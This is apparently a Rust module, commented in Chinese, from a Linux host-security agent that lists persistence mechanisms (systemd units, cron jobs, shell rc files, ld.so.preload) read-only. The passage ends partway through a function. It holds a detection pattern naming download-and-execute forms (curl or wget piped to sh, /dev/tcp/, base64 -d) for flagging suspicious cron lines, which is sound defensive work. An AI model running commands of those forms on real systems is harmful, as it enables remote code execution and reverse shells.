//! 持久化（`wist-agentd investigate persistence`）：**重启之后，还有什么会自己跑起来**。
//!
//! 这是威胁驻留的第一问，也是防火墙和漏洞扫描器都看不见的一类事实：它们看的是"现在有什么在跑"，
//! 而这一题看的是"**下次开机谁会自己起来**"。现场最典型的答案是三种：运维留的临时脚本、
//! 某个被忘掉的定时任务、以及攻击者留的 systemd 单元 —— 三者从配置上看长得一样，所以这里
//! **只给证据，不猜意图**。
//!
//! 与采集面的分工：`ServiceLifecycle` 是服务生命周期**事件**（谁起了、谁失败了）；
//! 这里是**配置状态**（谁被 enable 了）。与已规划的 `service` 题的分工：
//! 那题答"现在是不是活着、为什么退出"，这题答"开机时会不会被拉起"。
//!
//! 三条边界：
//!
//! 1. **不 exec `systemctl`**：enable 状态就是 `/etc/systemd/system/*.wants/` 下的符号链接，
//!    `masked` 就是指向 `/dev/null` 的链接 —— 全是文件事实。
//! 2. **命令只以脱敏后的整行出现**：定时任务与 systemd 的 `ExecStart*` 给出完整命令行，
//!    但一律先过 `investigation/redaction-policy.toml` 的出口策略。
//! 3. **读不到 = `denied` / `unknown`**：非 root 读不到用户 crontab，那节必须如实说。

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};

use crate::config::agent_config::AgentConfig;
use crate::doctor::Status;
use crate::investigate::{FileStamp, Finding, InvestigateRequest, Row};
use crate::investigate_accounts::{PasswdEntry, is_login_shell, parse_passwd};
use crate::investigate_probe::{RECENT_DAYS, Tally, age_days, metadata_of, stamp, truncate_rows};

const SYSTEMD_DIR: &str = "/etc/systemd/system";
const PACKAGED_DIRS: &[&str] = &["/usr/lib/systemd/system", "/lib/systemd/system"];
const CRON_FILES: &[&str] = &["/etc/crontab", "/etc/anacrontab"];
const CRON_DIRS: &[&str] = &[
    "/etc/cron.d",
    "/var/spool/cron/crontabs",
    "/var/spool/cron",
    "/var/spool/cron/atjobs",
];
const CRON_PERIODIC_DIRS: &[&str] = &[
    "/etc/cron.hourly",
    "/etc/cron.daily",
    "/etc/cron.weekly",
    "/etc/cron.monthly",
];
const HOOK_DIRS: &[&str] = &["/etc/profile.d"];
const SHELL_RC_FILES: &[&str] = &[
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".profile",
    ".zshrc",
    ".zprofile",
];
const SYSTEM_RC_FILES: &[&str] = &["/etc/bash.bashrc", "/etc/profile"];
/// shell rc 文件只为算 sha256 读内容：异常大的文件不把内存/IO 拖满。
const MAX_RC_HASH_BYTES: u64 = 4 * 1024 * 1024;

/// 一个“近 N 天新增/变更”的持久化项（供 `persistence.recent` 汇总）。
struct Recent {
    section: &'static str,
    label: String,
    age_days: u64,
    /// 这一项对应的**变更文件**（启用链接 / 单元文件 / cron 文件）
    /// 与它的绝对时间：`recent` 行靠它和告警时间线拼。
    stamp: FileStamp,
}

pub(crate) fn investigate(
    request: &InvestigateRequest,
    _config: Option<&AgentConfig>,
) -> Result<Vec<Finding>, String> {
    if !cfg!(target_os = "linux") {
        return Err(
            "persistence 调查暂只支持 Linux（macOS 的 launchd 域需要只读查询命令白名单）".into(),
        );
    }
    let top = request.top;
    let mut recent = Vec::new();
    let units = units_finding(top, &mut recent);
    let scheduled = scheduled_finding(top, &mut recent);
    let shell_rc = shell_rc_finding(top, &mut recent);
    let hooks = hooks_finding(top, &mut recent);
    let recent_finding = recent_finding(&recent, top);
    Ok(vec![units, scheduled, shell_rc, hooks, recent_finding])
}

// ---------------------------------------------------------------------------
// systemd：enable 状态 = .wants/.requires 下的符号链接
// ---------------------------------------------------------------------------

fn units_finding(top: usize, recent: &mut Vec<Recent>) -> Finding {
    let mut tally = Tally::default();
    if !Path::new(SYSTEMD_DIR).exists() {
        return Finding::new(
            "persistence.units",
            Status::Ok,
            "未发现 systemd 单元目录",
            format!("{SYSTEMD_DIR} 不存在"),
        )
        .coverage(tally.coverage());
    }
    let Some(entries) = tally.list(Path::new(SYSTEMD_DIR)) else {
        return Finding::new(
            "persistence.units",
            Status::Unknown,
            "无法读取 systemd 单元目录",
            format!("{SYSTEMD_DIR} 不可读"),
        )
        .coverage(tally.coverage())
        .limit("以 root 重跑才完整");
    };

    // 先把条目分成两类：`.wants/.requires` 目录（enable 的证据）与顶层单元文件。
    // 分两次看是为了让顶层文件能回答“它到底有没有被启用”—— 单次遍历做不到：
    // 遍历顺序不保证，文件可能排在它的 `.wants` 链接之前。
    let mut wants: Vec<(String, Vec<PathBuf>)> = Vec::new();
    let mut fragments: Vec<PathBuf> = Vec::new();
    for entry in entries {
        let name = file_name(&entry);
        if name.ends_with(".wants") || name.ends_with(".requires") {
            if let Some(links) = tally.list(&entry) {
                wants.push((name, links));
            }
        } else if is_unit_fragment(&name) {
            fragments.push(entry);
        }
    }
    let enabled_units: BTreeSet<String> = wants
        .iter()
        .flat_map(|(_, links)| links.iter())
        .map(|link| file_name(link))
        .filter(|unit| is_unit_fragment(unit))
        .collect();

    // 本地/异常来源排在前面：它们才是这题想让人看的东西；打包单元只是对账。
    let mut interesting: Vec<Row> = Vec::new();
    let mut packaged_rows: Vec<Row> = Vec::new();
    let mut masked = 0usize;
    let mut local_units: BTreeSet<String> = BTreeSet::new();
    let mut seen_units: BTreeSet<String> = BTreeSet::new();

    for (target, links) in &wants {
        for link in links {
            let unit = file_name(link);
            // 同一个单元可能在多个 target 里启用（multi-user + graphical）：只列一行。
            if !is_unit_fragment(&unit) || !seen_units.insert(unit.clone()) {
                continue;
            }
            let is_masked = is_dev_null_link(link);
            let is_local = Path::new(SYSTEMD_DIR).join(&unit).exists();
            if is_masked {
                masked += 1;
            }
            if is_local {
                local_units.insert(unit.clone());
            }
            let mut note = if is_masked {
                "masked（指向 /dev/null）".to_string()
            } else if is_local && packaged(&unit) {
                format!("本地覆盖（与打包同名）；由 {target} 启用")
            } else if is_local {
                format!("本地单元文件（非包管理）；由 {target} 启用")
            } else if packaged(&unit) {
                format!("打包单元；由 {target} 启用")
            } else {
                format!("来源未知；由 {target} 启用")
            };
            // 单元文件实际执行什么：`ExecStart` / `ExecStartPre`（整行交给脱敏策略）。
            if !is_masked && let Some(exec) = unit_exec_summary(&unit, &mut tally) {
                note.push('；');
                note.push_str(&exec);
            }
            // 已启用行的“变更项”是 `.wants` 里的链结（enable 动作），不是单元文件内容；
            // 链接的 mtime 就是启用时刻。单元文件本身的 mtime 没在这里给（见 limits）。
            let link_meta = metadata_of(link);
            let mut row = Row::new(unit.clone(), target.clone(), note);
            if let Some(metadata) = &link_meta {
                row = row.stamped(stamp(link, metadata));
            }
            if is_masked || is_local || !packaged(&unit) {
                interesting.push(row);
            } else {
                packaged_rows.push(row);
            }
            if let Some(metadata) = &link_meta
                && let Some(days) = age_days(metadata)
                && days <= RECENT_DAYS
            {
                push_recent(
                    recent,
                    Recent {
                        section: "units",
                        label: unit,
                        age_days: days,
                        stamp: stamp(link, metadata),
                    },
                );
            }
        }
    }

    for entry in &fragments {
        let name = file_name(entry);
        let Some(metadata) = metadata_of(entry) else {
            continue;
        };
        if is_dev_null_link(entry) {
            masked += 1;
            interesting.push(
                Row::new(name, "masked", "指向 /dev/null（禁止启动）")
                    .stamped(stamp(entry, &metadata)),
            );
            continue;
        }
        // 已启用的会在上面 .wants 那一轮列过（不重复）；不是普通文件（目录/链接）就不猜。
        if !metadata.is_file() || enabled_units.contains(&name) {
            continue;
        }
        local_units.insert(name.clone());
        let mut note = local_fragment_note(packaged(&name)).to_string();
        if let Some(exec) = unit_exec_summary(&name, &mut tally) {
            note.push('；');
            note.push_str(&exec);
        }
        interesting.push(Row::new(name.clone(), "local", note).stamped(stamp(entry, &metadata)));
        if let Some(days) = age_days(&metadata)
            && days <= RECENT_DAYS
        {
            push_recent(
                recent,
                Recent {
                    section: "units",
                    label: name,
                    age_days: days,
                    stamp: stamp(entry, &metadata),
                },
            );
        }
    }
    let enabled = enabled_units.len();

    interesting.extend(packaged_rows);
    let (rows, omitted) = truncate_rows(interesting, top);

    let status = if recent.iter().any(|item| item.section == "units") {
        Status::Warn
    } else {
        Status::Ok
    };
    let mut detail = format!(
        "启用单元 {enabled} 个；本地单元文件 {} 个；masked {masked} 个",
        local_units.len()
    );
    if omitted > 0 {
        let _ = std::fmt::Write::write_fmt(&mut detail, format_args!("；另有 {omitted} 条未列出"));
    }
    let mut finding = Finding::new(
        "persistence.units",
        status,
        if status == Status::Ok {
            "开机自启单元已列出".to_string()
        } else {
            format!("近 {RECENT_DAYS} 天有单元被启用")
        },
        detail,
    )
    .rows(rows)
    .coverage(tally.coverage());
    if !local_units.is_empty() {
        finding = finding.hint(
            "本地单元文件（/etc/systemd/system 下的实体文件）不是包管理器装的：确认每个的来源",
        );
    }
    finding
        .limit("只读 /etc/systemd/system 与包目录，不调用 systemctl")
        .limit("不判断单元现在是否 active/失败 —— 那是 service 题")
        .limit("已启用单元的时间来自 .wants 链接（启用时刻），不是单元文件内容的 mtime")
        .limit("ExecStart / ExecStartPre 只读单元文件本身，不展开 drop-in")
}

fn packaged(unit: &str) -> bool {
    PACKAGED_DIRS
        .iter()
        .any(|dir| Path::new(dir).join(unit).exists())
}

/// 单元文件的实际路径：本地覆盖优先，其次包管理目录。
fn unit_path(unit: &str) -> Option<PathBuf> {
    let local = Path::new(SYSTEMD_DIR).join(unit);
    if local.is_file() {
        return Some(local);
    }
    PACKAGED_DIRS
        .iter()
        .map(|dir| Path::new(dir).join(unit))
        .find(|path| path.is_file())
}

/// 从单元文件里取 `ExecStart` / `ExecStartPre`，拼成一段供证据行备注使用。
fn unit_exec_summary(unit: &str, tally: &mut Tally) -> Option<String> {
    let path = unit_path(unit)?;
    let text = tally.read(&path)?;
    let lines = unit_exec_lines(&text);
    if lines.is_empty() {
        None
    } else {
        Some(lines.join("；"))
    }
}

/// 只保留 `ExecStart` / `ExecStartPre` 指令行；顺带拼回 systemd 的反斜杠续行，
/// 不展开 drop-in，不执行。
fn unit_exec_lines(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut pending = String::new();
    for raw in text.lines() {
        let line = raw.trim();
        if pending.is_empty() && (line.is_empty() || line.starts_with('#') || line.starts_with(';'))
        {
            continue;
        }
        if let Some(rest) = line.strip_suffix('\\') {
            pending.push_str(rest.trim_end());
            pending.push(' ');
            continue;
        }
        if pending.is_empty() {
            push_exec_line(line, &mut out);
        } else {
            pending.push_str(line);
            let joined = std::mem::take(&mut pending);
            push_exec_line(&joined, &mut out);
        }
    }
    if !pending.is_empty() {
        push_exec_line(pending.trim_end(), &mut out);
    }
    out
}

fn push_exec_line(line: &str, out: &mut Vec<String>) {
    let Some((key, value)) = line.split_once('=') else {
        return;
    };
    let key = key.trim();
    let value = value.trim();
    if (key == "ExecStart" || key == "ExecStartPre") && !value.is_empty() {
        out.push(format!("{key}={value}"));
    }
}

/// 指向 `/dev/null` 的链接 = systemd 的 masked。
fn is_dev_null_link(path: &Path) -> bool {
    fs::read_link(path)
        .ok()
        .is_some_and(|target| target == Path::new("/dev/null"))
}

/// 顶层本地单元文件的说明：**必须**把“未启用”说出来。
///
/// 这一节的问句是“重启后什么会自己起来”，一个只是躺在 `/etc/systemd/system` 里、
/// 没有被任何 `.wants` 拉起的文件不属于这个问句；把它列成“自启”会让人去查一个不会跑的东西。
fn local_fragment_note(packaged: bool) -> &'static str {
    if packaged {
        "本地覆盖（与打包同名）；当前未启用"
    } else {
        "本地单元文件（非包管理）；当前未启用"
    }
}

/// 普通文件（不跟随符号链接）：cron 目录里的链接可能指向任意文件（如 `/etc/shadow`），
/// 读它等于把无关内容拖进报告。
fn is_plain_file(path: &Path) -> bool {
    metadata_of(path).is_some_and(|metadata| metadata.is_file() && !metadata.is_symlink())
}

/// 有来源就带上它的绝对时间；没有就保持旧形状。
fn with_stamp(row: Row, stamp: Option<&FileStamp>) -> Row {
    match stamp {
        Some(stamp) => row.stamped(stamp.clone()),
        None => row,
    }
}

fn push_recent(recent: &mut Vec<Recent>, item: Recent) {
    if !recent
        .iter()
        .any(|existing| existing.section == item.section && existing.label == item.label)
    {
        recent.push(item);
    }
}

fn is_unit_fragment(name: &str) -> bool {
    const SUFFIXES: &[&str] = &[
        ".service",
        ".socket",
        ".timer",
        ".path",
        ".mount",
        ".automount",
        ".target",
        ".slice",
        ".scope",
        ".swap",
        ".device",
    ];
    SUFFIXES.iter().any(|suffix| name.ends_with(suffix))
}

// ---------------------------------------------------------------------------
// 定时任务：cron / at / 周期目录
// ---------------------------------------------------------------------------

/// 用户 crontab 的两个常见落点（Debian/Ubuntu 的 crontabs/ 与 RHEL 的直接 <user>）。
fn is_user_crontab_dir(dir: &Path) -> bool {
    matches!(
        dir.to_str(),
        Some("/var/spool/cron/crontabs" | "/var/spool/cron")
    )
}

/// 一个 cron 来源文件的时间信息：相对天数给 `recent` 用，绝对时间给行用。
struct CronSource {
    age_days: Option<u64>,
    stamp: Option<FileStamp>,
}

impl CronSource {
    fn of(path: &Path) -> Self {
        let metadata = metadata_of(path);
        Self {
            age_days: metadata.as_ref().and_then(age_days),
            stamp: metadata.as_ref().map(|metadata| stamp(path, metadata)),
        }
    }
}

fn scheduled_finding(top: usize, recent: &mut Vec<Recent>) -> Finding {
    let mut tally = Tally::default();
    let mut rows: Vec<Row> = Vec::new();
    let mut downloads: Vec<String> = Vec::new();
    let mut jobs = 0usize;
    let mut user_crontab_files = 0usize;
    let mut user_crontab_denied = false;

    for file in CRON_FILES {
        let path = Path::new(file);
        let Some(text) = tally.read(path) else {
            continue;
        };
        let file_info = CronSource::of(path);
        scan_cron_text(
            &text,
            path,
            &mut rows,
            &mut downloads,
            &mut jobs,
            recent,
            &file_info,
        );
    }
    for dir in CRON_DIRS {
        let dir = Path::new(dir);
        let user_crontab = is_user_crontab_dir(dir);
        let denied_before = tally.denied;
        let Some(entries) = tally.list(dir) else {
            if user_crontab && tally.denied > denied_before {
                user_crontab_denied = true;
            }
            continue;
        };
        let mut files: Vec<PathBuf> = entries
            .into_iter()
            .filter(|path| is_plain_file(path))
            .collect();
        files.sort();
        if user_crontab {
            user_crontab_files += files.len();
        }
        for path in files {
            let denied_before = tally.denied;
            let Some(text) = tally.read(&path) else {
                if user_crontab && tally.denied > denied_before {
                    user_crontab_denied = true;
                }
                continue;
            };
            let file_info = CronSource::of(&path);
            scan_cron_text(
                &text,
                &path,
                &mut rows,
                &mut downloads,
                &mut jobs,
                recent,
                &file_info,
            );
        }
    }
    for dir in CRON_PERIODIC_DIRS {
        let dir = Path::new(dir);
        let Some(entries) = tally.list(dir) else {
            continue;
        };
        let mut files: Vec<PathBuf> = entries
            .into_iter()
            .filter(|path| is_plain_file(path))
            .collect();
        files.sort();
        for path in files {
            jobs += 1;
            let file_info = CronSource::of(&path);
            let note = match file_info.age_days {
                Some(days) if days <= RECENT_DAYS => {
                    if let Some(stamp) = &file_info.stamp {
                        push_recent(
                            recent,
                            Recent {
                                section: "scheduled",
                                label: path.display().to_string(),
                                age_days: days,
                                stamp: stamp.clone(),
                            },
                        );
                    }
                    format!("周期脚本；{days} 天前有变更")
                }
                _ => "周期脚本".to_string(),
            };
            rows.push(with_stamp(
                Row::new(path.display().to_string(), "periodic", note),
                file_info.stamp.as_ref(),
            ));
        }
    }

    let (rows, omitted) = truncate_rows(rows, top);
    let (status, title) = if !downloads.is_empty() {
        (
            Status::Warn,
            format!("{} 个定时任务会下载并执行", downloads.len()),
        )
    } else if user_crontab_denied {
        (Status::Unknown, "用户 crontab 不可读".to_string())
    } else {
        (Status::Ok, "定时任务已列出".to_string())
    };
    let mut detail = format!("定时任务 {jobs} 个");
    if !downloads.is_empty() {
        let _ = std::fmt::Write::write_fmt(
            &mut detail,
            format_args!("；其中 {} 个是「下载并执行」", downloads.len()),
        );
    }
    let user_crontab_note = user_crontab_note(user_crontab_denied, user_crontab_files);
    let _ = std::fmt::Write::write_fmt(&mut detail, format_args!("；{user_crontab_note}"));
    if omitted > 0 {
        let _ = std::fmt::Write::write_fmt(&mut detail, format_args!("；另有 {omitted} 条未列出"));
    }
    let mut finding = Finding::new("persistence.scheduled", status, title, detail)
        .rows(rows)
        .coverage(tally.coverage());
    if !downloads.is_empty() {
        finding = finding.hint("下载并执行的定时任务是最常见的驻留形态：核对每个的来源与 URL");
    }
    finding
        .limit("定时任务给出完整命令行（已过脱敏策略）；program 仍取首个绝对路径")
        .limit(
            "非 root 读不到用户 crontab（/var/spool/cron*；可给 agentd CAP_DAC_READ_SEARCH 或只读 ACL）",
        )
}

fn scan_cron_text(
    text: &str,
    source: &Path,
    rows: &mut Vec<Row>,
    downloads: &mut Vec<String>,
    jobs: &mut usize,
    recent: &mut Vec<Recent>,
    file_info: &CronSource,
) {
    let jobs_before = *jobs;
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        // 环境变量行（`MAILTO=…` 之类）不是任务。
        let first = line.split_whitespace().next().unwrap_or("");
        if first.contains('=') && !first.starts_with('/') {
            continue;
        }
        *jobs += 1;
        let program = program_of(line, source);
        let download = looks_like_download_exec(line);
        if download {
            downloads.push(program.clone());
        }
        let note = if download {
            "下载并执行".to_string()
        } else {
            "证据".to_string()
        };
        // `label` 保留 program；`value` 放完整命令行（脱敏由 `Row::new` 统一做）。
        rows.push(with_stamp(
            Row::new(program, line.to_string(), note),
            file_info.stamp.as_ref(),
        ));
    }
    // 一个文件里可能有多条任务：`recent` 只记一项（变更单位是文件，不是行）。
    if *jobs > jobs_before
        && let Some(days) = file_info.age_days
        && days <= RECENT_DAYS
        && let Some(stamp) = &file_info.stamp
    {
        push_recent(
            recent,
            Recent {
                section: "scheduled",
                label: source.display().to_string(),
                age_days: days,
                stamp: stamp.clone(),
            },
        );
    }
}

/// `persistence.scheduled` 的 detail 里区分“没有用户 crontab”与“读不到”。
fn user_crontab_note(denied: bool, files: usize) -> String {
    if denied {
        "用户 crontab 不可读（denied）".to_string()
    } else if files == 0 {
        "无用户 crontab".to_string()
    } else {
        format!("用户 crontab {files} 个文件")
    }
}

/// 从 cron 行里取 program（`label` 用）：按来源格式跳过时间/用户字段，取命令首个词。
///
/// `/etc/crontab` / `/etc/cron.d/*` 是 `5 个时间字段 + user + command`；用户 crontab
/// 没有 user；`/etc/anacrontab` 是 `period delay job-id command`。at 作业文件不是 cron
/// 语法，回退到“首个绝对路径”。
fn program_of(line: &str, source: &Path) -> String {
    let tokens: Vec<&str> = line.split_whitespace().collect();
    let first = tokens.first().copied().unwrap_or("");
    if first.is_empty() {
        return String::new();
    }
    let skip = if is_user_crontab_file(source) {
        if first.starts_with('@') { 1 } else { 5 }
    } else if source == Path::new("/etc/anacrontab") {
        3
    } else if source == Path::new("/etc/crontab") || source.starts_with("/etc/cron.d") {
        if first.starts_with('@') { 2 } else { 6 }
    } else {
        return tokens
            .iter()
            .find(|token| token.starts_with('/'))
            .copied()
            .unwrap_or(first)
            .to_string();
    };
    tokens.get(skip).copied().unwrap_or(first).to_string()
}

fn is_user_crontab_file(path: &Path) -> bool {
    path.parent()
        .and_then(Path::to_str)
        .is_some_and(|parent| parent == "/var/spool/cron/crontabs" || parent == "/var/spool/cron")
}

/// 只需要"像不像"，不需要精确：这四类模式在正常运维里极少出现，命中就值得人看一眼。
fn looks_like_download_exec(line: &str) -> bool {
    let lowered = line.to_ascii_lowercase();
    let fetches = lowered.contains("curl") || lowered.contains("wget");
    let pipes_to_shell = lowered.contains("| sh")
        || lowered.contains("|sh")
        || lowered.contains("| bash")
        || lowered.contains("|bash")
        || lowered.contains("| /bin/sh")
        || lowered.contains("| /bin/bash");
    (fetches && pipes_to_shell)
        || lowered.contains("/dev/tcp/")
        || lowered.contains("base64 -d")
        || lowered.contains("base64 --decode")
}

// ---------------------------------------------------------------------------
// shell 启动文件（用户级持久化）
// ---------------------------------------------------------------------------

fn shell_rc_finding(top: usize, recent: &mut Vec<Recent>) -> Finding {
    let mut tally = Tally::default();
    let Some(passwd_text) = tally.read(Path::new("/etc/passwd")) else {
        return Finding::new(
            "persistence.shell_rc",
            Status::Unknown,
            "shell 启动文件无法判定",
            "读取 /etc/passwd 失败",
        )
        .coverage(tally.coverage())
        .limit("需要可读的 /etc/passwd 才能枚举可登录账号的家目录");
    };
    let users = parse_passwd(&passwd_text);
    let owner_names: BTreeMap<u32, String> = users
        .iter()
        .map(|user| (user.uid, user.name.clone()))
        .collect();
    let candidates = shell_rc_candidates(&users);

    let mut rows: Vec<Row> = Vec::new();
    let mut recent_changes = 0usize;
    for path in &candidates {
        let metadata = match fs::symlink_metadata(path) {
            Ok(metadata) => metadata,
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => continue,
            Err(err) => {
                tally.checked += 1;
                tally.count_error(&err);
                continue;
            }
        };
        if metadata.is_dir() {
            continue;
        }
        let file_stamp = stamp(path, &metadata);
        let age = age_days(&metadata);
        let recent_change = age.is_some_and(|days| days <= RECENT_DAYS);
        if recent_change {
            recent_changes += 1;
            if let Some(days) = age {
                push_recent(
                    recent,
                    Recent {
                        section: "shell_rc",
                        label: path.display().to_string(),
                        age_days: days,
                        stamp: file_stamp.clone(),
                    },
                );
            }
        }
        rows.push(shell_rc_row(path, &metadata, &owner_names, &mut tally));
    }

    let total = rows.len();
    let (rows, omitted) = truncate_rows(rows, top);
    let status = if recent_changes > 0 {
        Status::Warn
    } else {
        Status::Ok
    };
    let title = if recent_changes > 0 {
        format!("近 {RECENT_DAYS} 天有 shell 启动文件变更")
    } else {
        "shell 启动文件已列出".to_string()
    };
    let mut detail =
        format!("shell 启动文件 {total} 项；近 {RECENT_DAYS} 天有变更 {recent_changes} 项");
    if omitted > 0 {
        let _ = std::fmt::Write::write_fmt(&mut detail, format_args!("；另有 {omitted} 条未列出"));
    }
    let mut finding = Finding::new("persistence.shell_rc", status, title, detail)
        .rows(rows)
        .coverage(tally.coverage());
    if recent_changes > 0 {
        finding =
            finding.hint("新增/改动的 shell 启动文件会在下次登录时执行：确认是否来自安装包或运维");
    }
    finding
        .limit("只枚举 /etc/passwd 中可登录账号家目录下的 6 个 shell rc 文件与 /etc/bash.bashrc、/etc/profile")
        .limit("只回传元数据与 sha256，不回传文件正文")
}

/// shell rc 候选集：两个系统级文件 + 每个可登录账号家目录下的 6 个文件，不递归。
fn shell_rc_candidates(users: &[PasswdEntry]) -> Vec<PathBuf> {
    let mut seen: BTreeSet<PathBuf> = BTreeSet::new();
    for file in SYSTEM_RC_FILES {
        seen.insert(PathBuf::from(file));
    }
    for user in users {
        if !is_login_shell(&user.shell) {
            continue;
        }
        if !user.home.starts_with('/') || user.home == "/" {
            continue;
        }
        for name in SHELL_RC_FILES {
            seen.insert(Path::new(&user.home).join(name));
        }
    }
    seen.into_iter().collect()
}

/// 一个 shell rc 文件 → 一行证据（路径 / 属主 / 权限 / 大小 / mtime+ctime / sha256）。
fn shell_rc_row(
    path: &Path,
    metadata: &fs::Metadata,
    owner_names: &BTreeMap<u32, String>,
    tally: &mut Tally,
) -> Row {
    let (uid, mode) = owner_and_mode(metadata);
    let owner = match owner_names.get(&uid) {
        Some(name) => format!("{name}({uid})"),
        None => format!("uid {uid}"),
    };
    let digest = if metadata.is_file() && !metadata.is_symlink() {
        hash_rc_file(path, tally)
    } else {
        tally.checked += 1;
        None
    };
    let mut note = format!("属主 {owner} · 权限 {:04o} · {} 字节", mode, metadata.len());
    if metadata.is_symlink() {
        note.push_str(" · 符号链接（未跟随）");
    }
    if let Some(days) = age_days(metadata).filter(|days| *days <= RECENT_DAYS) {
        let _ = std::fmt::Write::write_fmt(&mut note, format_args!(" · {days} 天前有变更"));
    }
    let value = match digest {
        Some(digest) => format!("sha256:{digest}"),
        None if metadata.is_symlink() || !metadata.is_file() => "sha256: 未计算".to_string(),
        None => "sha256: 不可读".to_string(),
    };
    Row::new(path.display().to_string(), value, note).stamped(stamp(path, metadata))
}

/// 流式算 sha256；不把正文留在任何结构里。超过上限记 skipped。
fn hash_rc_file(path: &Path, tally: &mut Tally) -> Option<String> {
    use sha2::{Digest as _, Sha256};
    tally.checked += 1;
    let mut file = match fs::File::open(path) {
        Ok(file) => file,
        Err(err) => {
            tally.count_error(&err);
            return None;
        }
    };
    let mut hasher = Sha256::new();
    let mut buffer = [0u8; 8192];
    let mut total = 0u64;
    loop {
        let read = match file.read(&mut buffer) {
            Ok(0) => break,
            Ok(read) => read,
            Err(err) => {
                tally.count_error(&err);
                return None;
            }
        };
        total += read as u64;
        if total > MAX_RC_HASH_BYTES {
            tally.skipped += 1;
            return None;
        }
        hasher.update(&buffer[..read]);
    }
    Some(format!("{:x}", hasher.finalize()))
}

#[cfg(unix)]
fn owner_and_mode(metadata: &fs::Metadata) -> (u32, u32) {
    use std::os::unix::fs::MetadataExt;
    (metadata.uid(), metadata.mode() & 0o7777)
}

#[cfg(not(unix))]
fn owner_and_mode(_: &fs::Metadata) -> (u32, u32) {
    (0, 0)
}

// ---------------------------------------------------------------------------
// loader / shell / rc 钩子
// ---------------------------------------------------------------------------

fn hooks_finding(top: usize, recent: &mut Vec<Recent>) -> Finding {
    let mut tally = Tally::default();
    let mut rows: Vec<Row> = Vec::new();
    let mut status = Status::Ok;
    let mut preload_libs = 0usize;

    // /etc/ld.so.preload：非空就意味着"每个进程启动时都会加载这些库"—— 最强的持久化信号。
    let preload = Path::new("/etc/ld.so.preload");
    if let Some(metadata) = metadata_of(preload) {
        let text = tally.read(preload).unwrap_or_default();
        let libs: Vec<&str> = text
            .lines()
            .map(str::trim)
            .filter(|line| !line.is_empty())
            .collect();
        preload_libs = libs.len();
        let preload_stamp = stamp(preload, &metadata);
        if !libs.is_empty() {
            status = Status::Fail;
            for lib in libs.iter().take(top) {
                rows.push(
                    Row::new((*lib).to_string(), "ld.so.preload", "所有进程启动时加载")
                        .stamped(preload_stamp.clone()),
                );
            }
        }
        if let Some(days) = age_days(&metadata)
            && days <= RECENT_DAYS
            && !libs.is_empty()
        {
            push_recent(
                recent,
                Recent {
                    section: "hooks",
                    label: "/etc/ld.so.preload".to_string(),
                    age_days: days,
                    stamp: preload_stamp,
                },
            );
        }
    }

    // /etc/rc.local：老式开机脚本，仍被不少发行版保留。
    let rc_local = Path::new("/etc/rc.local");
    let mut other_hooks = 0usize;
    if let Some(metadata) = metadata_of(rc_local) {
        let days = age_days(&metadata);
        let recent_change = days.is_some_and(|days| days <= RECENT_DAYS);
        let rc_stamp = stamp(rc_local, &metadata);
        if recent_change {
            status = worse(status, Status::Warn);
            push_recent(
                recent,
                Recent {
                    section: "hooks",
                    label: "/etc/rc.local".to_string(),
                    age_days: days.unwrap_or(0),
                    stamp: rc_stamp.clone(),
                },
            );
        }
        rows.push(
            Row::new(
                "/etc/rc.local".to_string(),
                "开机执行",
                if recent_change {
                    format!("近 {RECENT_DAYS} 天有变更")
                } else {
                    "证据".to_string()
                },
            )
            .stamped(rc_stamp),
        );
        other_hooks += 1;
    }

    // /etc/profile.d：登录时执行（所有用户）。
    // 每个脚本一行：目录聚合行没有“来源文件”，也就没有有意义的 mtime。
    for dir in HOOK_DIRS {
        let dir = Path::new(dir);
        let Some(entries) = tally.list(dir) else {
            continue;
        };
        let mut files: Vec<PathBuf> = entries
            .into_iter()
            .filter(|path| path.extension().and_then(|ext| ext.to_str()) == Some("sh"))
            .collect();
        files.sort();
        for path in &files {
            let metadata = metadata_of(path);
            let age = metadata.as_ref().and_then(age_days);
            let file_stamp = metadata.as_ref().map(|metadata| stamp(path, metadata));
            let recent_change = age.is_some_and(|days| days <= RECENT_DAYS);
            if recent_change {
                status = worse(status, Status::Warn);
                if let (Some(days), Some(file_stamp)) = (age, &file_stamp) {
                    push_recent(
                        recent,
                        Recent {
                            section: "hooks",
                            label: path.display().to_string(),
                            age_days: days,
                            stamp: file_stamp.clone(),
                        },
                    );
                }
            }
            let note = match age {
                Some(days) if days <= RECENT_DAYS => format!("{days} 天前有变更"),
                _ => String::new(),
            };
            rows.push(with_stamp(
                Row::new(path.display().to_string(), "登录时执行", note),
                file_stamp.as_ref(),
            ));
            other_hooks += 1;
        }
    }

    let (rows, omitted) = truncate_rows(rows, top);
    let mut detail = format!(
        "ld.so.preload {} 条；其它钩子 {} 项",
        preload_libs, other_hooks
    );
    if omitted > 0 {
        let _ = std::fmt::Write::write_fmt(&mut detail, format_args!("；另有 {omitted} 条未列出"));
    }
    let title = match status {
        Status::Fail => "ld.so.preload 非空".to_string(),
        Status::Warn => format!("近 {RECENT_DAYS} 天有钩子变更"),
        _ => "未发现异常的加载/登录钩子".to_string(),
    };
    let mut finding = Finding::new("persistence.hooks", status, title, detail)
        .rows(rows)
        .coverage(tally.coverage());
    if preload_libs > 0 {
        finding = finding
            .hint("ld.so.preload 会让**每个**进程加载指定库：正常发行版里它应当为空或不存在");
    }
    finding.limit(
        "hooks 只覆盖 ld.so.preload / rc.local / profile.d；shell rc 文件见 persistence.shell_rc",
    )
}

// ---------------------------------------------------------------------------
// 近 N 天新增（把三节的时间信号汇总成一条可执行的线索）
// ---------------------------------------------------------------------------

fn recent_finding(recent: &[Recent], top: usize) -> Finding {
    let rows: Vec<Row> = recent
        .iter()
        .map(|item| {
            Row::new(
                item.label.clone(),
                format!("{} 天前", item.age_days),
                item.section.to_string(),
            )
            .stamped(item.stamp.clone())
        })
        .collect();
    let (rows, omitted) = truncate_rows(rows, top);
    let status = if recent.is_empty() {
        Status::Ok
    } else {
        Status::Warn
    };
    let mut detail = if recent.is_empty() {
        format!("近 {RECENT_DAYS} 天没有新增/变更的持久化项")
    } else {
        format!("近 {RECENT_DAYS} 天新增/变更 {} 项", recent.len())
    };
    if omitted > 0 {
        let _ = std::fmt::Write::write_fmt(&mut detail, format_args!("；另有 {omitted} 条未列出"));
    }
    Finding::new(
        "persistence.recent",
        status,
        if recent.is_empty() {
